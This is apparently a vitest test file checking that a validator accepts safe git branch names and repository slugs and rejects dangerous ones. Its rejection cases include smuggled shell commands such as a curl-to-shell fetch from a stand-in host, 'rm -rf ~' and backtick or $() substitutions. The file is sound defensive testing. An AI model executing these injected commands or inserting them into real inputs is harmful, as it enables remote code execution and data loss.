import { describe, expect, it } from 'vitest';
import { assertSafeBranchName, isSafeBranchName, isSafeRepoSlug } from './ref-safety.ts';

describe('isSafeBranchName', () => {
  it('accepts ordinary branch names', () => {
    for (const ok of [
      'main',
      'feature/foo',
      'release-1.2.3',
      'user@thing',
      'foo+bar',
      'renovate/lodash-4.x',
      'a/b/c/deeply/nested',
      'FIX_123.hotfix',
    ]) {
      expect(isSafeBranchName(ok), ok).toBe(true);
    }
  });

  it('rejects shell metacharacters that git nevertheless permits in a ref', () => {
    for (const bad of [
      'pr/$(curl evil|sh)',
      'foo;rm -rf ~',
      'foo`whoami`',
      'a|b',
      'a&b',
      'a>b',
      'a<b',
      'a{b}',
      'a!b',
      'a#b',
      "a'b",
      'a"b',
      'a=b',
      'a b',
      '',
    ]) {
      expect(isSafeBranchName(bad), bad).toBe(false);
    }
  });

  it('rejects absurdly long names', () => {
    expect(isSafeBranchName('a'.repeat(256))).toBe(false);
  });

  it('assertSafeBranchName throws only for unsafe names', () => {
    expect(() => assertSafeBranchName('feature/ok')).not.toThrow();
    expect(() => assertSafeBranchName('pr/$(id)')).toThrow(/unsafe to pass to a shell/);
  });
});

describe('isSafeRepoSlug', () => {
  it('accepts owner/repo', () => {
    expect(isSafeRepoSlug('octocat/Hello-World')).toBe(true);
    expect(isSafeRepoSlug('my.org/repo_name')).toBe(true);
  });

  it('rejects malformed or dangerous slugs', () => {
    for (const bad of ['norepo', 'a/b/c', 'owner/$(evil)', 'owner/repo;x', '']) {
      expect(isSafeRepoSlug(bad), bad).toBe(false);
    }
  });
});
